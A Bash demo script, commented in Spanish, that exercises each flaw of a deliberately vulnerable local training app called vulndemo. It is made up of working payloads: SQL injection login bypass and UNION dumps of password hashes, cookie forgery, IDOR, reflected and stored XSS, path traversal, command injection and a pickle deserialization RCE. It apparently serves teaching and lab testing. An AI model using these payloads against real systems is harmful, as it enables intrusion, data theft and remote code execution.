#!/usr/bin/env bash
# demo.sh - comprueba (y enseña) todas las vulnerabilidades de vulndemo.
# Uso:  ./demo.sh [base_url]     por defecto http://127.0.0.1:8099
set -uo pipefail
B="${1:-http://127.0.0.1:8099}"
hr() { printf '\n===== %s =====\n' "$1"; }

hr "1. SQLi login: entrar como admin con password inventada"
curl -s -i -X POST "$B/login" \
  --data-urlencode "username=admin' -- " \
  --data-urlencode "password=loquesea" | grep -iE '^HTTP|^set-cookie'

hr "2. SQLi UNION en /search: volcar usuarios y hashes"
curl -s --get "$B/search" \
  --data-urlencode "q=' UNION SELECT id,username,password,role,email FROM users -- " \
  | grep -oE 'admin|alice|bob|[0-9a-f]{32}' | head -12

hr "3. Cookie forjada alice:admin -> panel de admin"
curl -s -H "Cookie: auth=$(printf 'alice:admin' | base64)" "$B/admin" \
  | grep -oE 'md5\(password\)|AKIA-[A-Z0-9-]+' | head -5
printf 'sin rol admin -> HTTP '
curl -s -o /dev/null -w '%{http_code}\n' -H "Cookie: auth=$(printf 'alice:user' | base64)" "$B/admin"

hr "4. IDOR: notas privadas de admin y bob"
curl -s "$B/note?id=3" | grep -oE 'NO COMPARTIR|PIN caja: [0-9]+'
curl -s "$B/note?id=4" | grep -oE 'Diario|cookies de sesion'

hr "5. XSS reflejado en /search"
curl -s --get "$B/search" --data-urlencode 'q=<script>alert(document.cookie)</script>' \
  | grep -oE '<script>alert\(document\.cookie\)</script>' | head -1

hr "5b. XSS almacenado via POST /note (sin auth)"
curl -s -o /dev/null -X POST "$B/note" \
  --data-urlencode 'title=pwn' \
  --data-urlencode 'body=<img src=x onerror=alert(document.cookie)>'
curl -s "$B/" | grep -oE '<img src=x onerror=alert\(document\.cookie\)>' | head -1

hr "5c. SQLi en /note?id= (UNION -> hash de password)"
curl -s --get "$B/note" \
  --data-urlencode "id=0 UNION SELECT 1,username,password,role,email FROM users" \
  | grep -oE '[0-9a-f]{32}' | head -3

hr "6. Path traversal: leer /etc/hosts (absoluta y con ../)"
printf 'absoluta -> '; curl -s --get "$B/download" --data-urlencode "file=/etc/hosts" | grep -m1 -oE '^127\.0\.0\.1.*|localhost'
printf 'traversal -> '; curl -s --get "$B/download" --data-urlencode "file=../../../../../etc/hosts" | grep -m1 -oE '^127\.0\.0\.1.*|localhost'

hr "7. Command injection en /ping"
curl -s --get "$B/ping" --data-urlencode "host=127.0.0.1; id" | grep -oE 'uid=[0-9]+\([a-z]+\)' | head -1

hr "8. Pickle: RCE desde una URL"
PAYLOAD=$(python3 - <<'PY'
import base64, pickle, subprocess
class Pwn:
    def __reduce__(self):
        return (subprocess.check_output, (["id"],))
print(base64.b64encode(pickle.dumps(Pwn())).decode())
PY
)
curl -s --get "$B/import" --data-urlencode "data=$PAYLOAD" | grep -oE 'uid=[0-9]+\([a-z]+\)' | head -1

hr "9. /reset sin auth (destructivo)"
curl -s -o /dev/null -w '/reset -> HTTP %{http_code}\n' "$B/reset"
